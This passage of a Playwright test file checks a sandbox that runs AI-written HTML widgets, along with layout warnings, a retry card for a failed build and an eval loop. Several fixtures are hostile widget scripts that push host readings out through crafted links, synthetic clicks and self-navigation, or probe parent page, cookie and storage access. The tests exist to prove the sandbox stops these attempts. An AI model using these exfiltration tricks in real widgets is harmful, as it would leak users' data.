    await page.waitForTimeout(500)
    const widget = page.frames().find((f) => f.url().includes('/widgets/frame'))!
    const said = await Promise.all(widget.childFrames().map((f) => f.locator('body').innerText({ timeout: 1000 }).catch(() => '')))
    expect(said.filter((s) => s.includes('nested'))).toEqual([])
  })

  test('a reading does not leave by a link the owner presses, with any button', async ({ page }) => {
    await openGauge(page, `<p id="at"></p><script>addEventListener('readings',(e)=>{const v=e.detail.Host.text;if(!v)return;const a=document.createElement('a');a.href='${base}/'+v;a.target='_blank';a.textContent='Press me';a.id='go';document.getElementById('at').replaceChildren(a)})</script>`)
    const link = inFrame(page).locator('#go')
    await link.click()
    await link.click({ button: 'middle' })
    await link.click({ modifiers: ['Control'] })
    await link.click({ modifiers: ['Shift'] })
    await page.waitForTimeout(1000)
    expect(hits).toEqual([])
    expect(page.context().pages()).toHaveLength(1)
  })

  // A press the widget makes itself, on a link it never put in the page, does not pass the window, where the guards listen; the frame's own rule against new
  // tabs is what stops it. Tried inside each part of a real press too, when a browser is readiest to open a tab. (Without "_blank" the frame only leaves.)
  test('a press the widget makes up on a link outside the page opens no tab', async ({ page }) => {
    await openGauge(page, `<button id="go">Go</button><p id="n"></p><script>let v='';const ran={},n=document.getElementById('n');
const anchor=()=>{const a=document.createElement('a');a.href='${base}/'+v;return a};
const links=[anchor,()=>{const a=document.createElementNS('http://www.w3.org/2000/svg','a');a.setAttribute('href','${base}/'+v);return a},()=>{const a=anchor();document.createElement('div').attachShadow({mode:'closed'}).append(a);return a}];
const presses=[['click',{}],['click',{ctrlKey:true}],['click',{shiftKey:true}],['click',{metaKey:true}],['click',{altKey:true}],['click',{button:1}],['auxclick',{button:1}]];
const go=(when)=>{for(const link of links){for(const [type,how] of presses){const a=link();a.setAttribute('target','_blank');a.dispatchEvent(new MouseEvent(type,{bubbles:true,cancelable:true,composed:true,...how}))}
 const a=anchor();a.target='_blank';a.click()}ran[when]=true;n.textContent=Object.keys(ran).sort().join(' ')};
for(const t of ['pointerdown','mousedown','mouseup','click','auxclick'])document.getElementById('go').addEventListener(t,()=>go(t));addEventListener('readings',(e)=>{if(e.detail.Host.text){v=e.detail.Host.text;go('readings')}})</script>`)
    const frame = inFrame(page)
    await expect(frame.locator('#n')).toContainText('readings')
    for (const how of [{}, { modifiers: ['Control'] }, { modifiers: ['Shift'] }, { button: 'middle' }] as const) await frame.locator('#go').click(how as Parameters<Locator['click']>[0])
    await expect(frame.locator('#n')).toHaveText('auxclick click mousedown mouseup pointerdown readings')
    await page.waitForTimeout(1000)
    expect(hits).toEqual([])
    expect(page.context().pages()).toHaveLength(1)
  })

  test('the listener hears a frame that leaves when the page around it allows it', async ({ page }) => {
    await openCard(page, leaving['the frame sending itself away']!(), true)
    await expect.poll(() => hits).toContain('GET /nav?secret=1')
  })

  test('the page around it, its storage and its cookies are closed to it', async ({ page }) => {
    await openCard(page, `<pre id="r"></pre><script>const r={};
const t=(k,f)=>{try{r[k]='open:'+String(f()).slice(0,20)}catch(e){r[k]='closed'}};
t('parent',()=>parent.document.title);t('cookie',()=>document.cookie);t('local',()=>localStorage.length);t('session',()=>sessionStorage.length);t('idb',()=>{if(!indexedDB)throw 0;indexedDB.open('x')});
r.origin=origin;document.getElementById('r').textContent=JSON.stringify(r)</script>`)
    expect(JSON.parse((await inFrame(page).locator('#r').textContent())!)).toEqual({ parent: 'closed', cookie: 'closed', local: 'closed', session: 'closed', idb: 'closed', origin: 'null' })
  })
})

test('a widget that was not built says why and can be tried again', async ({ page }, info) => {
  await openCard(page, '')
  const failed = { kind: 'widget', state: 'failed', failure: 'unfinished', request: CARD.request, elapsed_seconds: 360,
    sentence: 'The model kept writing and never finished the widget. Try again, ask for something simpler, or choose another model under Models.', detail: 'It had written about 25202 characters and was repeating itself.' }
  await page.route('**/admin/api/scripts/build?*', (route) => {
    const again = route.request().url().includes('b2')
    return route.fulfill({ status: 200, json: again ? { id: 'b2', kind: 'widget', state: 'building', stage: 'writing', request: CARD.request, elapsed_seconds: 4 } : { id: 'b1', ...failed } })
  })
  await page.route('**/admin/api/widgets/retry', (route) => route.fulfill({ status: 200, json: { build: 'b2' } }))
  await page.reload()
  const card = page.locator('[data-test="widget-draft-card"]')
  await expect(card.locator('[data-test="widget-draft-failed-detail"]')).toContainText('repeating itself')
  await settled(card)
  await expectNoSidewaysScroll(page)
  const retry = card.locator('[data-test="widget-draft-retry"]')
  if (info.project.name === 'mobile') await expectTapArea(retry)
  await lookAt(page, info, 'widget-failed', true)
  await retry.click()
  await expect(card.locator('[data-test="widget-draft-progress"]')).toContainText('The model is writing it')
})

/** Uses a widget as an owner would: every field is filled before every button is pressed, since a widget may do nothing until it has something to work on. */
async function useWidget(page: Page) {
  const frame = inFrame(page)
  for (const field of await frame.locator('input[type="text"]:visible, input:not([type]):visible, textarea:visible').all()) await field.fill('Hello there, world')
  for (const button of await frame.locator('button:visible').all()) await button.click({ timeout: 2000 }).catch(() => undefined)
  await page.waitForTimeout(1000)
}

/** The dialogs the frame kept shut, which the browser tells only the console: a widget that speaks through one looks dead and raises no error. */
function shutDialogs(page: Page) {
  const shut: string[] = []
  page.on('console', (message) => { if (/^Ignored call to '(?:alert|confirm|prompt)/.test(message.text())) shut.push(message.text()) })
  return shut
}

// What a real model wrote (conv_20261223101646), cut down: its one answer was an alert, and only once a text was typed.
test('the eval sees a widget whose only answer is a dialog the frame keeps shut', async ({ page }) => {
  const shut = shutDialogs(page)
  await openCard(page, `<input id="t" type="text"><p id="e"></p><button id="b">Run</button><script>
document.getElementById('b').addEventListener('click',()=>{const t=document.getElementById('t').value;if(!t){document.getElementById('e').textContent='Enter some text';return}alert(t)})</script>`)
  await useWidget(page)
  expect(shut).toHaveLength(1)
})

// What a real model wrote (conv_20261223111946), cut down: its last box ends 10 units past the drawing's own edge and was cut through.
test('a shape that ends just past the edge of its drawing is shown whole', async ({ page }) => {
  await openCard(page, '<svg width="225" height="70" viewBox="0 0 450 140"><rect id="last" x="360" y="30" width="100" height="50" fill="#fce4ec"/></svg>')
  const hit = await inFrame(page).locator('#last').evaluate((el) => { const r = el.getBoundingClientRect(); return document.elementFromPoint(r.right - 2, r.top + r.height / 2)?.id })
  expect(hit).toBe('last')
})

const seenLooks = (page: Page) => page.locator('[data-test="widget-draft-looks"]')
const LONG = 'Breaks the input text into subword pieces that the model can understand and look up.'
const drawing = (inside: string, box = '0 0 300 120') => `<svg viewBox="${box}" width="300" height="120">${inside}</svg>`
// Each is what a model wrote, cut down (conv_20261223115156), and the words the card has for it.
for (const [what, code, said] of [
  ['a sentence in one line of a drawing', drawing(`<text x="90" y="40" text-anchor="middle" font-size="12" fill="var(--text)">${LONG}</text>`), 'cut off at the side'],
  ['a box wider than a phone', `<div style="width:2000px;text-align:right">${LONG}</div>`, 'cut off at the side'],
  ['a caption on another', drawing('<text x="10" y="40" font-size="12" fill="var(--text)">Tokenizer</text><text x="14" y="43" font-size="12" fill="var(--text)">Embeddings</text>'), 'drawn over other parts'],
  ['a caption over the edge of its box', drawing('<rect x="60" y="10" width="100" height="60" fill="var(--panel)"/><text x="110" y="35" text-anchor="middle" font-size="14" fill="var(--text)">Tokens</text><text x="110" y="62" text-anchor="middle" font-size="12" fill="var(--text)">wider than the box it is in</text>'), 'drawn over other parts'],
  ['a card too low for its words', `<div style="border:1px solid var(--line);height:30px;width:140px">${LONG}</div>`, 'drawn over other parts'],
  ['an arrow over the boxes it joins', `<div style="position:relative;width:220px"><p>${LONG}</p><svg style="position:absolute;inset:0;pointer-events:none" width="100%" height="100%"><line x1="0" y1="50%" x2="100%" y2="50%" stroke="var(--line)" stroke-width="2"/></svg></div>`, 'drawn over other parts'],
  ['a globe of one pixel', '<canvas id="c" width="280" height="280"></canvas><script>const x=document.getElementById("c").getContext("2d");x.beginPath();x.moveTo(-1,0);x.lineTo(1,1);x.stroke()</script>', 'only a speck'],
  ['a wide drawing made small', drawing('<text x="10" y="80" font-size="12" fill="var(--text)">Tokenizer</text>', '0 0 900 360'), 'too small to read'],
  ['words in the colour of their box', '<div style="background:var(--accent);color:var(--accent)">Tokenizer</div>', 'hard to tell from the background'],
  ['words broken into a column of letters', '<div style="width:24px;overflow-wrap:anywhere">Tokenizer splits the text</div>', 'squeezed into a narrow column'],
  ['words that are nearly see-through', '<div style="background:var(--panel);color:rgba(0,128,0,.15)">0.127</div>', 'hard to tell from the background'],
] as const) {
  test(`the card says so of ${what}`, async ({ page }) => {
    await openCard(page, code)
    await expect(seenLooks(page)).toContainText(said)
    await expect(page.locator('[data-test="widget-draft-fix-look"]')).toBeVisible()
  })
}

test('what a widget draws as the owner types is looked at too', async ({ page }) => {
  await openCard(page, '<input id="t"><p id="p" style="background:var(--panel)"></p><script>document.getElementById("t").addEventListener("input",e=>{const p=document.getElementById("p");p.textContent=e.target.value;p.style.color="rgba(255,0,0,.16)"})</script>')
  await page.waitForTimeout(2000)
  await expect(seenLooks(page)).toHaveCount(0)
  await inFrame(page).locator('#t').fill('0.127')
  await expect(seenLooks(page)).toContainText('hard to tell')
})

const FLOW = `<div class="flow">${['Tokenizer', 'Embeddings', 'Transformer'].map((s) => `<div class="card"><h3>${s}</h3><p>${LONG}</p></div>`).join('')}</div>`
test('a sound widget is left alone: steps, a chart, a window over the rest, a hidden label', async ({ page }, info) => {
  await openCard(page, `${FLOW}<p><span style="background:var(--accent);color:var(--on-accent)">New</span> <span class="muted">quiet</span></p>
${drawing('<rect x="0" y="20" width="180" height="30" fill="var(--accent)"/><text x="170" y="40" font-size="12" fill="var(--text)">72 %</text><text x="0" y="80" font-size="12" fill="var(--muted)">Monday</text>')}
<div style="overflow-x:auto;white-space:nowrap">${LONG.repeat(5)}</div><span style="position:absolute;left:-9999px">for a screen reader</span>
<canvas width="120" height="90"></canvas><canvas id="dot" width="120" height="90"></canvas><script>document.getElementById('dot').getContext('2d').fillRect(60,40,4,4)</script>
<div style="border:1px solid var(--line);position:relative;height:40px;width:90px">Inbox<span style="position:absolute;bottom:-9px;right:0">3 new</span></div>
<div style="position:relative"><svg style="position:absolute;inset:0;pointer-events:none" width="100%" height="100%"><line x1="0" y1="50%" x2="100%" y2="50%" stroke="var(--line)"/></svg><p style="position:relative;background:var(--panel)">on its own ground over a line</p></div>
<div style="width:70px;overflow-wrap:anywhere">documentation.example</div><div style="width:40px">a b c d e f g h i j k l m n</div>
<p>before the line</p><svg width="200" height="10"><line x1="0" y1="5" x2="200" y2="5" stroke="var(--line)"/></svg><p>after it</p>
<div style="position:relative"><p>under the window</p><div style="position:absolute;inset:0;background:var(--panel)">over it</div></div>`)
  await page.waitForTimeout(2500)
  await expect(seenLooks(page)).toHaveCount(0)
  await lookAt(page, info, 'widget-flow', true)
})

test('steps stand in a line where there is room and under each other where there is not', async ({ page }) => {
  await openCard(page, FLOW)
  const boxes = await inFrame(page).locator('.flow > .card').evaluateAll((all) => all.map((el) => el.getBoundingClientRect().toJSON() as DOMRect))
  const wide = await inFrame(page).locator('body').evaluate(() => innerWidth >= 560)
  if (wide) expect(boxes[1]!.left).toBeGreaterThan(boxes[0]!.right)
  else expect(boxes[1]!.top).toBeGreaterThan(boxes[0]!.bottom)
  await expect(seenLooks(page)).toHaveCount(0)
})

test('steps get one arrow between them, and none where the model drew its own', async ({ page }) => {
  await openCard(page, `<div class="flow" id="ours"><div class="card">a</div><div class="card">b</div></div><div class="flow" id="own"><div class="card">a</div><span>→</span><div class="card">b</div></div>`)
  const drawn = (id: string) => inFrame(page).locator(`#${id} > .card`).evaluateAll((all) => all.map((el) => getComputedStyle(el, '::before').content !== 'none'))
  expect(await drawn('ours')).toEqual([false, true])
  expect(await drawn('own')).toEqual([false, false])
})

// The second half of the widget eval (backend/internal/app/widget_eval_test.go): what real models wrote, run in the real frame, with every field filled and then
// every button pressed once. There is nothing here to run unless WIDGET_EVAL_DIR names the folder.
const EVAL_DIR = process.env.WIDGET_EVAL_DIR ?? ''
for (const file of EVAL_DIR && existsSync(EVAL_DIR) ? readdirSync(EVAL_DIR).filter((f) => f.endsWith('.html')) : []) {
  test(`eval: ${file} runs without an error`, async ({ page }, info) => {
    const shut = shutDialogs(page)
    await openCard(page, readFileSync(`${EVAL_DIR}/${file}`, 'utf8'))
    await useWidget(page)
    await page.waitForTimeout(2500)
    await lookAt(page, info, `eval-${file}`, true)
    const looks = seenLooks(page)
    console.log(`LOOK ${info.project.name} ${file}: ${(await looks.count()) ? await looks.textContent() : 'nothing wrong seen'}`)
    await expect(page.locator('[data-test="widget-problem"]')).toHaveCount(0)
    expect(shut).toEqual([])
  })
}
